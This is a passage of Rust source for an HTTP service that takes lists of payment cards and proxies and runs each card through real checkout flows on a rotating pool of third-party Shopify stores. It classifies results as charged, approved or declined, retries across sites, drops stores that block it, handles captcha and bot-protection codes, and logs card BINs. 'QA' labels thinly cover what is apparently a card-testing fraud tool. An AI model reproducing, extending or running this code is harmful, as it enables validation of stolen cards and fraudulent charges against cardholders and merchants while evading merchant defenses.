                | "CHECKPOINT_REQUIRED"
                | "BOT_PROTECTION"
        )
    }

    fn is_site_error_api_code(code: &str) -> bool {
        let upper = code.trim().to_ascii_uppercase();
        if upper.is_empty() || is_approved_api_code(&upper) || is_bot_api_code(&upper) {
            return false;
        }
        upper.contains("DELIVERY")
            || upper.contains("MERCHANDISE")
            || upper.contains("VARIANT")
            || upper.contains("TAX_")
            || upper.contains("ARTIFACT")
            || upper.contains("PAYMENTS_METHOD")
            || upper.contains("PAYMENT_FLEXIBILITY")
            || upper.contains("INVALID_SESSION_TOKEN")
            || upper.contains("INVALID_PAYMENT_METHOD")
            || upper.contains("PRICE_MISMATCH")
            || upper.contains("PROPOSED_GATEWAY_UNAVAILABLE")
            || upper == "VALIDATION_CUSTOM"
    }

    fn sanitize_api_response(response: &str, _code: &str) -> String {
        let upper = response.trim().to_ascii_uppercase();
        if matches!(
            upper.as_str(),
            "UNKNOWN"
                | "UNKNOWN_ERROR"
                | "GENERIC_ERROR"
                | "PAYMENT_FAILED"
                | "ERROR"
                | "FAILED"
                | ""
        ) {
            return "CARD_DECLINED".to_string();
        }
        response.trim().to_string()
    }

    fn action_required_is_captcha(fields: &CapturedFields) -> bool {
        let action = fields
            .action_type
            .as_deref()
            .unwrap_or("")
            .trim()
            .to_ascii_lowercase();
        let offer = fields
            .action_offer_type
            .as_deref()
            .unwrap_or("")
            .trim()
            .to_ascii_lowercase();
        let challenge = fields
            .action_challenge_type
            .as_deref()
            .unwrap_or("")
            .trim()
            .to_ascii_lowercase();
        action.contains("captcha") || offer == "captcha" || challenge.contains("captcha")
    }

    fn classify_session_outcome(
        session: &DynamicSession,
        poll_observed: bool,
        fallback_price: f64,
        fallback_currency: Option<&str>,
        site: &str,
        steps: Vec<String>,
    ) -> CheckOutcome {
        let fields = session.captured_fields();
        let diag = session.submit_diagnostic();
        let mut price = if !session.ctx().total_amount.trim().is_empty() {
            session.ctx().total_amount.clone()
        } else if !session.ctx().merchandise_amount.trim().is_empty() {
            session.ctx().merchandise_amount.clone()
        } else {
            format!("{:.2}", fallback_price)
        };
        if price == "0.00" {
            price = format!("{:.2}", fallback_price);
        }
        let currency =
            if session.ctx().currency.len() == 3 && !session.ctx().currency.contains("REDACTED") {
                session.ctx().currency.clone()
            } else {
                fallback_currency.unwrap_or("USD").to_string()
            };
        let raw_code = fields
            .processing_error_code
            .clone()
            .or_else(|| fields.submit_first_error_code.clone())
            .or_else(|| diag.first_error_code.clone())
            .unwrap_or_default();
        let poll_receipt_type = fields.poll_receipt_type.clone();
        let receipt_type = poll_receipt_type
            .clone()
            .or_else(|| fields.submit_receipt_type.clone());
        let submit_type = fields.submit_result_type.clone();
        let mut outcome = "error";
        let mut response = String::new();
        let mut message = String::new();
        let mut code = raw_code.clone();
        let mut action_captcha = false;

        if let Some(receipt) = receipt_type.as_deref() {
            if is_charged_receipt_type(receipt) {
                outcome = "charged";
                response = "ORDER_PLACED".to_string();
                message = "Payment Successful".to_string();
                code.clear();
            } else if receipt.trim().eq_ignore_ascii_case("ActionRequiredReceipt") {
                if action_required_is_captcha(fields) {
                    outcome = "error";
                    response = "CAPTCHA_REQUIRED".to_string();
                    code = if raw_code.is_empty() {
                        "CAPTCHA_REQUIRED".to_string()
                    } else {
                        raw_code.clone()
                    };
                    action_captcha = true;
                } else {
                    outcome = "approved";
                    response = "OTP_REQUIRED".to_string();
                    code = if raw_code.is_empty() {
                        "OTP_REQUIRED".to_string()
                    } else {
                        raw_code.clone()
                    };
                }
            } else if is_failed_receipt_type(receipt) {
                if fields.captcha_required || is_bot_api_code(&raw_code) {
                    outcome = "error";
                    response = if raw_code.is_empty() {
                        "CAPTCHA_REQUIRED".to_string()
                    } else {
                        raw_code.clone()
                    };
                    code = response.clone();
                } else if is_approved_api_code(&raw_code) {
                    outcome = "approved";
                    response = raw_code.clone();
                    code = raw_code.clone();
                } else if is_site_error_api_code(&raw_code)
                    || raw_code.eq_ignore_ascii_case("WAITING_PENDING_TERMS")
                {
                    outcome = "error";
                    response = if raw_code.is_empty() {
                        "site error".to_string()
                    } else {
                        raw_code.clone()
                    };
                    code = raw_code.clone();
                } else {
                    outcome = "declined";
                    response = sanitize_api_response(
                        if raw_code.is_empty() {
                            "CARD_DECLINED"
                        } else {
                            &raw_code
                        },
                        &raw_code,
                    );
                    code = if raw_code.is_empty() {
                        "CARD_DECLINED".to_string()
                    } else {
                        raw_code.clone()
                    };
                }
            }
        }

        if outcome == "error" && response.is_empty() && is_bot_api_code(&raw_code) {
            response = raw_code.clone();
            code = raw_code.clone();
        }
        if outcome == "error" && response.is_empty() && fields.captcha_required {
            outcome = "error";
            response = "CAPTCHA_REQUIRED".to_string();
            code = "CAPTCHA_REQUIRED".to_string();
        }
        if outcome == "error"
            && response.is_empty()
            && poll_receipt_type.is_none()
            && fields.poll_graphql_error_code.is_some()
        {
            let poll_code = fields.poll_graphql_error_code.clone().unwrap_or_default();
            response = poll_code.clone();
            code = poll_code;
        }
        if outcome == "error" && response.is_empty() && submit_type.is_some() {
            match submit_type.as_deref() {
                Some("SubmitRejected") | Some("SubmitFailed") => {
                    if is_approved_api_code(&raw_code) {
                        outcome = "approved";
                        response = raw_code.clone();
                        code = raw_code.clone();
                    } else if is_bot_api_code(&raw_code) {
                        outcome = "error";
                        response = raw_code.clone();
                        code = raw_code.clone();
                    } else if is_site_error_api_code(&raw_code)
                        || raw_code.eq_ignore_ascii_case("WAITING_PENDING_TERMS")
                    {
                        outcome = "error";
                        response = if raw_code.is_empty() {
                            "site error".to_string()
                        } else {
                            raw_code.clone()
                        };
                        code = raw_code.clone();
                    } else {
                        outcome = "declined";
                        response = sanitize_api_response(
                            if raw_code.is_empty() {
                                "CARD_DECLINED"
                            } else {
                                &raw_code
                            },
                            &raw_code,
                        );
                        code = if raw_code.is_empty() {
                            "CARD_DECLINED".to_string()
                        } else {
                            raw_code.clone()
                        };
                    }
                }
                Some("SubmitSuccess")
                | Some("SubmitAlreadyAccepted")
                | Some("SubmittedForCompletion")
                | Some("SubmitSuccessWithReceipt") => {
                    outcome = "error";
                    if poll_observed {
                        response = "Poll timeout: receipt still pending".to_string();
                        message = response.clone();
                    } else {
                        response = "Submit accepted but no receipt".to_string();
                    }
                }
                Some("CheckpointDenied") => {
                    outcome = "error";
                    let checkpoint_code = if raw_code.is_empty() {
                        "CHECKPOINT_REQUIRED".to_string()
                    } else {
                        raw_code.clone()
                    };
                    response = checkpoint_code.clone();
                    code = checkpoint_code;
                }
                Some("Throttled") | Some("TooManyRequests") => {
                    outcome = "error";
                    response = "THROTTLED".to_string();
                    code = if raw_code.is_empty() {
                        "THROTTLED".to_string()
                    } else {
                        raw_code.clone()
                    };
                }
                _ => {}
            }
        }
        if outcome == "error" && response.is_empty() {
            response = if raw_code.is_empty() {
                "site error".to_string()
            } else {
                raw_code.clone()
            };
        }
        if message.is_empty() {
            message = response.clone();
        }
        let final_raw_code = if raw_code.is_empty() {
            code.clone()
        } else {
            raw_code
        };
        let captcha_required = fields.captcha_required || action_captcha;
        CheckOutcome {
            outcome,
            response,
            message,
            code,
            gateway: "Shopify Payments".to_string(),
            price,
            currency,
            site: site.to_string(),
            raw_code: final_raw_code,
            steps,
            captcha_required,
            captcha_observed: poll_observed || captcha_required,
        }
    }

    fn apply_api_address(
        ctx: &mut FlowContext,
        host: &str,
        currency: Option<&str>,
        state: &ApiState,
    ) -> usize {
        let address_index = state.next_index();
        ctx.first_name = SYNTHETIC_QA_FIRST_NAME.to_string();
        ctx.last_name = SYNTHETIC_QA_LAST_NAME.to_string();
        ctx.email = SYNTHETIC_QA_EMAIL.to_string();
        if host.contains("minky") {
            let _ = AddressPool::apply_synthetic_uk_qa(ctx);
            ctx.address1 = "221B Baker St".to_string();
            ctx.city = "London".to_string();
            ctx.postal_code = "NW1 6XE".to_string();
            ctx.zone_code = "ENG".to_string();
            ctx.phone = "2079460123".to_string();
            ctx.phone_country_code = "GB".to_string();
            return address_index;
        }
        let upper_currency = currency.unwrap_or("").to_ascii_uppercase();
        if upper_currency == "USD" || upper_currency.is_empty() {
            if let Some(pool) = state.addresses.as_ref() {
                if pool.apply_to_context(address_index, ctx).is_ok() {
                    return address_index;
                }
            }
        }
        let (address1, city, postal, zone, country, phone) = match upper_currency.as_str() {
            "GBP" => (
                "221B Baker St",
                "London",
                "NW1 6XE",
                "ENG",
                "GB",
                "2079460123",
            ),
            "CAD" => (
                "88 Queen St W",
                "Toronto",
                "M5H 2M4",
                "ON",
                "CA",
                "4165550198",
            ),
            "AUD" => ("1 Martin Place", "Sydney", "2000", "NSW", "AU", "291234567"),
            "EUR" => (
                "Unter den Linden 77",
                "Berlin",
                "10117",
                "BE",
                "DE",
                "3020450",
            ),
            "JPY" => (
                "2-1 Marunouchi",
                "Tokyo",
                "100-0005",
                "13",
                "JP",
                "332138888",
            ),
            _ => (
                "350 Fifth Ave",
                "New York",
                "10118",
                "NY",
                "US",
                "2125550100",
            ),
        };
        ctx.address1 = address1.to_string();
        ctx.city = city.to_string();
        ctx.postal_code = postal.to_string();
        ctx.zone_code = zone.to_string();
        ctx.country_code = country.to_string();
        ctx.currency = if upper_currency.len() == 3 {
            upper_currency
        } else {
            "USD".to_string()
        };
        ctx.phone = phone.to_string();
        ctx.phone_country_code = country.to_string();
        address_index
    }

    async fn try_cart_add_fallbacks(session: &mut DynamicSession) -> bool {
        for method in 0..3u8 {
            let mut response = match method {
                0 => session.cart_add_multipart().await,
                1 => session.cart_add_form().await,
                _ => session.cart_add_json().await,
            };
            for retry in 0..2u8 {
                let ok = matches!(&response, Ok(resp) if resp.status.is_success());
                if ok {
                    return true;
                }
                let retryable_status = matches!(
                    &response,
                    Ok(resp)
                        if resp.status == StatusCode::TOO_MANY_REQUESTS
                            || resp.status == StatusCode::SERVICE_UNAVAILABLE
                );
                if retryable_status && retry == 0 {
                    tokio::time::sleep(Duration::from_millis(600)).await;
                    response = match method {
                        0 => session.cart_add_multipart().await,
                        1 => session.cart_add_form().await,
                        _ => session.cart_add_json().await,
                    };
                } else {
                    break;
                }
            }
        }
        false
    }

    async fn process_site_attempt(
        card: &CardSecret,
        site: &str,
        proxy: &NormalizedProxy,
        max_price: Option<f64>,
        state: &Arc<ApiState>,
    ) -> CheckOutcome {
        let selection = match fetch_products_for_site(site, proxy, max_price).await {
            Ok(selection) => selection,
            Err(err) => {
                return CheckOutcome {
                    outcome: "error",
                    response: err.clone(),
                    message: err,
                    code: String::new(),
                    gateway: "Shopify Payments".to_string(),
                    price: "0.00".to_string(),
                    currency: "USD".to_string(),
                    site: site.to_string(),
                    raw_code: String::new(),
                    steps: Vec::new(),
                    captcha_required: false,
                    captcha_observed: false,
                };
            }
        };
        let host = site
            .trim_start_matches("https://")
            .trim_start_matches("http://")
            .trim_end_matches('/')
            .to_string();
        let mut ctx = FlowContext {
            site: format!("https://{host}"),
            site_origin: format!("https://{host}/"),
            shop_domain: host.clone(),
            product_handle: selection.handle.clone(),
            variant_id: selection.variant_id.clone(),
            product_id: selection.product_id.clone(),
            stable_id: "1".to_string(),
            delivery_handle: String::new(),
            signed_handle: String::new(),
            payment_method_identifier: String::new(),
            shipping_amount: "0".to_string(),
            tax_initial_amount: "0".to_string(),
            tax_amount: "0".to_string(),
            total_amount: "0.00".to_string(),
            requires_shipping: selection.requires_shipping,
            merchandise_amount: format!("{:.2}", selection.price),
            ..FlowContext::default()
        };
        if let Some(currency) = selection.currency.as_deref() {
            if currency.len() == 3 {
                ctx.currency = currency.to_ascii_uppercase();
            }
        }
        apply_api_address(&mut ctx, &host, selection.currency.as_deref(), state);
        let mut session = match DynamicSession::new_with_proxy(ctx, proxy.normalized.as_deref()) {
            Ok(session) => session,
            Err(_) => {
                return CheckOutcome {
                    outcome: "error",
                    response: "TLS client error".to_string(),
                    message: "TLS client error".to_string(),
                    code: String::new(),
                    gateway: "Shopify Payments".to_string(),
                    price: "0.00".to_string(),
                    currency: "USD".to_string(),
                    site: site.to_string(),
                    raw_code: String::new(),
                    steps: Vec::new(),
                    captcha_required: false,
                    captcha_observed: false,
                };
            }
        };
        let mut steps = Vec::new();
        let mut cart_added = try_cart_add_fallbacks(&mut session).await;
        if !cart_added && proxy.normalized.is_some() {
            if let Ok(mut direct_session) =
                DynamicSession::new_with_proxy(session.ctx().clone(), None)
            {
                if try_cart_add_fallbacks(&mut direct_session).await {
                    session = direct_session;
                    cart_added = true;
                }
            }
        }
        if !cart_added {
            return CheckOutcome {
                outcome: "error",
                response: "Cart add failed".to_string(),
                message: "Cart add failed".to_string(),
                code: String::new(),
                gateway: "Shopify Payments".to_string(),
                price: format!("{:.2}", selection.price),
                currency: session.ctx().currency.clone(),
                site: site.to_string(),
                raw_code: String::new(),
                steps,
                captcha_required: false,
                captcha_observed: false,
            };
        }
        steps.push("cart_add".to_string());
        if session.cart_page_document().await.is_ok() {
            steps.push("cart_page".to_string());
        }
        if session.checkout_open_post_cart().await.is_ok() {
            steps.push("checkout_open".to_string());
        } else {
            return CheckOutcome {
                outcome: "error",
                response: "Checkout error".to_string(),
                message: "Checkout error".to_string(),
                code: String::new(),
                gateway: "Shopify Payments".to_string(),
                price: format!("{:.2}", selection.price),
                currency: session.ctx().currency.clone(),
                site: site.to_string(),
                raw_code: String::new(),
                steps,
                captcha_required: false,
                captcha_observed: false,
            };
        }
        // The pre-proposal captcha solver is intentionally not called in the
        // active API path: its 60s loop was previously cancelled by an 8s
        // wrapper and its token was never forwarded into GraphQL.
        match session.run_ap_proposal_flow().await {
            Ok(report) => {
                if let Some(reason) = ap_proposal_flow_block_reason(&report, session.ctx()) {
                    let raw = report.last_error_code.clone().unwrap_or_default();
                    let captcha_required = is_bot_api_code(&raw);
                    return CheckOutcome {
                        outcome: "error",
                        response: reason.clone(),
                        message: reason,
                        code: raw.clone(),
                        gateway: "Shopify Payments".to_string(),
                        price: format!("{:.2}", selection.price),
                        currency: session.ctx().currency.clone(),
                        site: site.to_string(),
                        raw_code: raw,
                        steps,
                        captcha_required,
                        captcha_observed: captcha_required,
                    };
                }
                steps.push("proposal".to_string());
            }
            Err(_) => {
                return CheckOutcome {
                    outcome: "error",
                    response: "site error: proposal request failed".to_string(),
                    message: "site error: proposal request failed".to_string(),
                    code: String::new(),
                    gateway: "Shopify Payments".to_string(),
                    price: format!("{:.2}", selection.price),
                    currency: session.ctx().currency.clone(),
                    site: site.to_string(),
                    raw_code: String::new(),
                    steps,
                    captcha_required: false,
                    captcha_observed: false,
                };
            }
        }
        if session.pci_card_fields_js().await.is_ok() {
            steps.push("pci_card_fields".to_string());
        }
        if session
            .pci_sessions_tokenize(&card.to_card_input("QA Tester"))
            .await
            .is_ok()
        {
            steps.push("pci_tokenize".to_string());
        }
        if session
            .submit_for_completion_ap_flow_with_recovery()
            .await
            .is_ok()
        {
            steps.push("submit".to_string());
        }
        let mut poll_observed = false;
        let submit_receipt_already_charged = session
            .captured_fields()
            .submit_receipt_type
            .as_deref()
            .map(is_charged_receipt_type)
            .unwrap_or(false);
        if !submit_receipt_already_charged
            && matches!(
                session.captured_fields().submit_result_type.as_deref(),
                Some("SubmitSuccess")
                    | Some("SubmitAlreadyAccepted")
                    | Some("SubmittedForCompletion")
                    | Some("SubmitSuccessWithReceipt")
            )
        {
            for attempt in 0..8 {
                if session.poll_for_receipt().await.is_err() {
                    break;
                }
                poll_observed = true;
                if attempt == 0 {
                    steps.push("poll".to_string());
                }
                let plan = plan_poll(session.captured_fields(), attempt + 1, 8);
                if plan.decision != PollDecision::Continue {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(plan.delay_ms.min(5000))).await;
            }
        }
        classify_session_outcome(
            &session,
            poll_observed,
            selection.price,
            selection.currency.as_deref(),
            site,
            steps,
        )
    }

    async fn run_check_with_retries(
        card: &CardSecret,
        card_raw: &str,
        pinned_site: Option<&str>,
        proxy: &NormalizedProxy,
        max_price: Option<f64>,
        state: Arc<ApiState>,
    ) -> CheckOutcome {
        let mut tried: HashSet<String> = HashSet::new();
        let mut last: Option<CheckOutcome> = None;
        if pinned_site.is_none() && site_infos().is_empty() {
            return CheckOutcome {
                outcome: "error",
                response: "NO SITES".to_string(),
                message: "NO SITES".to_string(),
                code: String::new(),
                gateway: "Shopify Payments".to_string(),
                price: "0.00".to_string(),
                currency: "USD".to_string(),
                site: String::new(),
                raw_code: String::new(),
                steps: Vec::new(),
                captcha_required: false,
                captcha_observed: false,
            };
        }
        for attempt in 0..=SITE_MAX_RETRIES {
            let pool = site_infos();
            let site = if let Some(pinned) = pinned_site {
                pinned.to_string()
            } else {
                match select_attempt_site(&pool, None, &mut tried, max_price) {
                    Some(site) => site,
                    None => {
                        if last.is_none() {
                            return CheckOutcome {
                                outcome: "error",
                                response: "NO SITES".to_string(),
                                message: "NO SITES".to_string(),
                                code: String::new(),
                                gateway: "Shopify Payments".to_string(),
                                price: "0.00".to_string(),
                                currency: "USD".to_string(),
                                site: String::new(),
                                raw_code: String::new(),
                                steps: Vec::new(),
                                captcha_required: false,
                                captcha_observed: false,
                            };
                        }
                        break;
                    }
                }
            };
            let outcome = process_site_attempt(card, &site, proxy, max_price, &state).await;
            if !site.is_empty() {
                let stat_outcome = check_outcome_stat_bucket(outcome.outcome);
                record_site_result(&site, stat_outcome);
                if pinned_site.is_none() && is_site_code_evictable(&outcome.raw_code) {
                    evict_site_on_evictable_code_to_path(
                        &site,
                        &outcome.raw_code,
                        false,
                        None,
                        &state.deny_list_path,
                    );
                }
            }
            let retryable = is_retryable_check_outcome(&outcome);
            let last_outcome = outcome.outcome;
            let last_response = outcome.response.clone();
            last = Some(outcome);
            if !retryable || attempt >= SITE_MAX_RETRIES {
                break;
            }
            let _ = (last_outcome, last_response);
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
        let mut outcome = last.unwrap_or_else(|| CheckOutcome {
            outcome: "error",
            response: "NO SITES".to_string(),
            message: "NO SITES".to_string(),
            code: String::new(),
            gateway: "Shopify Payments".to_string(),
            price: "0.00".to_string(),
            currency: "USD".to_string(),
            site: String::new(),
            raw_code: String::new(),
            steps: Vec::new(),
            captcha_required: false,
            captcha_observed: false,
        });
        let _ = card_raw;
        outcome.site = if outcome.site.is_empty() {
            outcome.site.clone()
        } else {
            outcome.site.clone()
        };
        outcome
    }

    async fn handle_check(req: HttpRequest, state: Arc<ApiState>) -> HttpResponse {
        let permit =
            match tokio::time::timeout(state.gate_wait, state.worker_sem.clone().acquire_owned())
                .await
            {
                Ok(Ok(permit)) => permit,
                _ => {
                    return HttpResponse::json(
                        503,
                        json!({"error": "at capacity", "statusCode": "RATE_LIMITED"}),
                    )
                }
            };
        state.stats.total.fetch_add(1, AtomicOrdering::Relaxed);
        state.stats.in_flight.fetch_add(1, AtomicOrdering::Relaxed);
        let started = Instant::now();
        let params = match parse_request_params(&req) {
            Ok(params) => params,
            Err((status, error)) => {
                state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                state.stats.errors.fetch_add(1, AtomicOrdering::Relaxed);
                drop(permit);
                return HttpResponse::json(status, json!({"error": error}));
            }
        };
        let proxy = match normalize_proxy(&params.proxy) {
            Ok(proxy) => proxy,
            Err(error) => {
                state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                state.stats.errors.fetch_add(1, AtomicOrdering::Relaxed);
                drop(permit);
                return HttpResponse::json(400, json!({"error": error}));
            }
        };
        let card = match parse_api_card(&params.cc) {
            Ok(card) => card,
            Err(error) => {
                state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                state.stats.errors.fetch_add(1, AtomicOrdering::Relaxed);
                drop(permit);
                return HttpResponse::json(400, json!({"error": error}));
            }
        };
        let pinned = if params.site.trim().is_empty() {
            None
        } else {
            Some(site_normalize_for_api(&params.site))
        };
        if pinned.is_none() && site_infos().is_empty() {
            state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
            state.stats.errors.fetch_add(1, AtomicOrdering::Relaxed);
            drop(permit);
            return HttpResponse::json(503, json!({"error": "No sites loaded"}));
        }
        let state_for_task = Arc::clone(&state);
        let card_for_task = card.clone();
        let cc_raw = params.cc.clone();
        let pinned_for_task = pinned.clone();
        let proxy_for_task = proxy.clone();
        let max_price = params.max_price;
        let result = tokio::time::timeout(state.card_deadline, async move {
            run_check_with_retries(
                &card_for_task,
                &cc_raw,
                pinned_for_task.as_deref(),
                &proxy_for_task,
                max_price,
                state_for_task,
            )
            .await
        })
        .await;
        state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
        drop(permit);
        match result {
            Ok(outcome) => {
                state.stats.record(outcome.outcome);
                if !matches!(outcome.outcome, "charged" | "approved") {
                    let bin = card.bin().to_string();
                    if let Ok(mut store) = state.debug.lock() {
                        let _ = store.save(&outcome.site, &bin, &outcome.response, &outcome.steps);
                    }
                }
                let elapsed = format!("{:.1}s", started.elapsed().as_secs_f64());
                let body = outcome.to_json(&params.cc, &proxy.display, &elapsed);
                HttpResponse::json(200, body)
            }
            Err(_) => HttpResponse::json(
                504,
                json!({
                    "error": "card check timeout",
                    "Response": "timeout",
                    "Gate": "",
                    "Charged": "False",
                    "Approved": "False"
                }),
            ),
        }
    }

    async fn handle_batch(req: HttpRequest, state: Arc<ApiState>) -> HttpResponse {
        if req.method != "POST" {
            return HttpResponse::json(405, json!({"error": "POST only"}));
        }
        let query = parse_pairs(&req.query);
        let proxy_raw = query.get("proxy").cloned().unwrap_or_default();
        let proxy = match normalize_proxy(&proxy_raw) {
            Ok(proxy) => proxy,
            Err(error) => return HttpResponse::json(400, json!({"error": error})),
        };
        let max_price = match query.get("under").filter(|value| !value.trim().is_empty()) {
            Some(value) => match value.trim().parse::<f64>() {
                Ok(parsed) if parsed.is_finite() => Some(parsed),
                _ => return HttpResponse::json(400, json!({"error": "Invalid under= value"})),
            },
            None => None,
        };
        let pinned = query
            .get("site")
            .map(|value| value.trim())
            .filter(|value| !value.is_empty())
            .map(site_normalize_for_api);
        let body = String::from_utf8_lossy(&req.body);
        let card_lines: Vec<String> = body
            .lines()
            .map(|line| line.trim().to_string())
            .filter(|line| !line.is_empty() && !line.starts_with('#'))
            .collect();
        if card_lines.is_empty() {
            return HttpResponse::json(400, json!({"error": "No valid CCs in body"}));
        }
        if pinned.is_none() && site_infos().is_empty() {
            return HttpResponse::json(503, json!({"error": "No sites"}));
        }
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<String>();
        let mut handles = Vec::new();
        for line in card_lines {
            let tx = tx.clone();
            let state = Arc::clone(&state);
            let proxy = proxy.clone();
            let pinned = pinned.clone();
            handles.push(tokio::spawn(async move {
                let _permit = match state.batch_sem.clone().acquire_owned().await {
                    Ok(permit) => permit,
                    Err(_) => return,
                };
                state.stats.total.fetch_add(1, AtomicOrdering::Relaxed);
                state.stats.in_flight.fetch_add(1, AtomicOrdering::Relaxed);
                let started = Instant::now();
                let card = match parse_api_card(&line) {
                    Ok(card) => card,
                    Err(error) => {
                        state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                        let value = json!({"CC": line, "error": error});
                        let _ = tx.send(value.to_string());
                        return;
                    }
                };
                let fut = run_check_with_retries(
                    &card,
                    &line,
                    pinned.as_deref(),
                    &proxy,
                    max_price,
                    Arc::clone(&state),
                );
                let outcome = match tokio::time::timeout(state.card_deadline, fut).await {
                    Ok(outcome) => outcome,
                    Err(_) => {
                        state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                        let value = json!({
                            "CC": line,
                            "error": "card check timeout",
                            "Response": "timeout",
                            "Gate": "",
                            "Charged": "False",
                            "Approved": "False"
                        });
                        let _ = tx.send(value.to_string());
                        return;
                    }
                };
                state.stats.in_flight.fetch_sub(1, AtomicOrdering::Relaxed);
                state.stats.record(outcome.outcome);
                if !matches!(outcome.outcome, "charged" | "approved") {
                    if let Ok(mut store) = state.debug.lock() {
                        let _ = store.save(
                            &outcome.site,
                            card.bin(),
                            &outcome.response,
                            &outcome.steps,
                        );
                    }
                }
                let elapsed = format!("{:.1}s", started.elapsed().as_secs_f64());
                let value = outcome.to_json(&line, &proxy.display, &elapsed);
                let _ = tx.send(value.to_string());
            }));
        }
        drop(tx);
        let mut lines = Vec::new();
        while let Some(line) = rx.recv().await {
            lines.push(line);
        }
        for handle in handles {
            let _ = handle.await;
        }
        HttpResponse::ndjson(200, &lines)
    }

    fn handle_health(state: &ApiState) -> HttpResponse {
        let sites = site_infos().len();
        let denied = read_deny_list_file(&state.deny_list_path).len();
        HttpResponse::json(
            200,
            json!({
                "status": "ok",
                "sites": sites,
                "workers_cap": state.max_workers,
                "workers_busy": state.stats.in_flight.load(AtomicOrdering::Relaxed),
                "sites_tracked": site_stats_total(),
                "sites_evicted": denied,
            }),
        )
    }

    fn site_detail_json() -> Vec<Value> {
        let mut rows: Vec<(String, SiteStat)> = site_stats_snapshot().into_iter().collect();
        rows.sort_by(|(a_url, a), (b_url, b)| {
            let a_bad = a.declined + a.errors;
            let b_bad = b.declined + b.errors;
            b_bad.cmp(&a_bad).then_with(|| a_url.cmp(b_url))
        });
        rows.truncate(200);
        rows.into_iter()
            .map(|(site, stat)| {
                json!({
                    "site": site,
                    "charged": stat.charged,
                    "approved": stat.approved,
                    "declined": stat.declined,
                    "errors": stat.errors,
                    "last_ts": stat.last_ts,
                })
            })
            .collect()
    }

    fn handle_stats(state: &ApiState) -> HttpResponse {
        let mut body = state.stats.to_json(state.start_unix, state.debug_size());
        if let Some(object) = body.as_object_mut() {
            object.insert("sites_detail".to_string(), json!(site_detail_json()));
            object.insert("sites_tracked".to_string(), json!(site_stats_total()));
            object.insert(
                "sites_evicted".to_string(),
                json!(read_deny_list_file(&state.deny_list_path).len()),
            );
            object.insert(
                "cpu_cores".to_string(),
                json!(std::thread::available_parallelism()
                    .map(|value| value.get())
                    .unwrap_or(1)),
            );
            object.insert(
                "active_checks".to_string(),
                json!(state.stats.in_flight.load(AtomicOrdering::Relaxed)),
            );
            object.insert("workers_cap".to_string(), json!(state.max_workers));
            object.insert("batch_workers".to_string(), json!(state.batch_workers));
            object.insert("sites".to_string(), json!(site_infos().len()));
        }
        HttpResponse::json(200, body)
    }

    fn handle_debug_list(state: &ApiState) -> HttpResponse {
        let now = unix_now();
        let mut failures = Vec::new();
        if let Ok(mut store) = state.debug.lock() {
            store.prune(now);
            for entry in store.entries.iter().rev() {
                failures.push(json!({
                    "id": entry.id,
                    "site": entry.site,
                    "card_bin": entry.card_bin,
                    "error": entry.error,
                    "age_s": now.saturating_sub(entry.ts_unix),
                    "steps": entry.steps.iter().map(|step| step.name.clone()).collect::<Vec<_>>(),
                }));
            }
        }
        HttpResponse::json(200, json!({"count": failures.len(), "failures": failures}))
    }

    fn handle_debug_detail(path: &str, state: &ApiState) -> HttpResponse {
        let id = path
            .split_once("/debug/")
            .map(|(_, rest)| rest.trim_matches('/').to_string())
            .unwrap_or_default();
        if id.is_empty() {
            return HttpResponse::json(404, json!({"error": "not found or expired (TTL=10min)"}));
        }
        let now = unix_now();
        let entry = state.debug.lock().ok().and_then(|mut store| {
            store.prune(now);
            store.entries.iter().find(|entry| entry.id == id).cloned()
        });
        match entry {
            None => HttpResponse::json(404, json!({"error": "not found or expired (TTL=10min)"})),
            Some(entry) => {
                let steps: Vec<Value> = entry
                    .steps
                    .iter()
                    .map(|step| {
                        json!({
                            "step": step.name,
                            "body": "",
                            "ts": step.ts_unix.to_string(),
                        })
                    })
                    .collect();
                HttpResponse::json(
                    200,
                    json!({
                        "id": entry.id,
                        "site": entry.site,
                        "card_bin": entry.card_bin,
                        "error": entry.error,
                        "ts": entry.ts_unix,
                        "ts_iso": entry.ts_unix.to_string(),
                        "steps": steps,
                    }),
                )
            }
        }
    }

    async fn dispatch(req: HttpRequest, state: Arc<ApiState>) -> HttpResponse {
        match (req.method.as_str(), req.path.as_str()) {
            ("GET", "/health") => handle_health(&state),
            ("GET", "/stats") | ("GET", "/api/stats") => handle_stats(&state),
            ("GET", "/debug") => handle_debug_list(&state),
            ("GET", path) if path.starts_with("/debug/") => handle_debug_detail(path, &state),
            ("POST", "/batch") => handle_batch(req, state).await,
            _ => handle_check(req, state).await,
        }
    }

    pub fn run_server() -> std::result::Result<(), String> {
        let port = env_string("PORT", &DEFAULT_PORT.to_string())
            .parse::<u16>()
            .unwrap_or(DEFAULT_PORT);
        let max_workers = env_usize("MAX_WORKERS", DEFAULT_MAX_WORKERS);
        let batch_workers = env_usize("BATCH_WORKERS", DEFAULT_BATCH_WORKERS);
        let card_deadline_secs = env_u64("CARD_DEADLINE_SECONDS", DEFAULT_CARD_DEADLINE_SECS);
        let gate_wait_ms = env_u64("GATE_WAIT_MS", DEFAULT_GATE_WAIT_MS);

        let sites_json = env_string("SITES_JSON", "rust-sh/sites.json");
        let mut sites_txt = env_string("SITES_FILE", "rust-sh/sites.txt");
        if !Path::new(&sites_txt).exists() && Path::new("sites.txt").exists() {
            sites_txt = "sites.txt".to_string();
        }
        let deny_list_path = env_string("SITES_DENYLIST", "sites.evicted.txt");
        let sites = load_site_pool_from_paths(&sites_json, &sites_txt, &deny_list_path);
        if sites.is_empty() {
            return Err(format!(
                "no sites loaded (sites_json={sites_json} sites_txt={sites_txt})"
            ));
        }
        let site_count = sites.len();
        store_site_pool(&sites);

        let addresses = {
            let path = env_string("ADDRESSES_FILE", "addresses.json");
            if Path::new(&path).exists() {
                AddressPool::load_from_file(&path).ok().map(Arc::new)
            } else if Path::new("rust-sh/addresses.json").exists() {
                AddressPool::load_from_file("rust-sh/addresses.json")
                    .ok()
                    .map(Arc::new)
            } else {
                None
            }
        };

        let state = Arc::new(ApiState {
            max_workers,
            batch_workers,
            card_deadline: Duration::from_secs(card_deadline_secs),
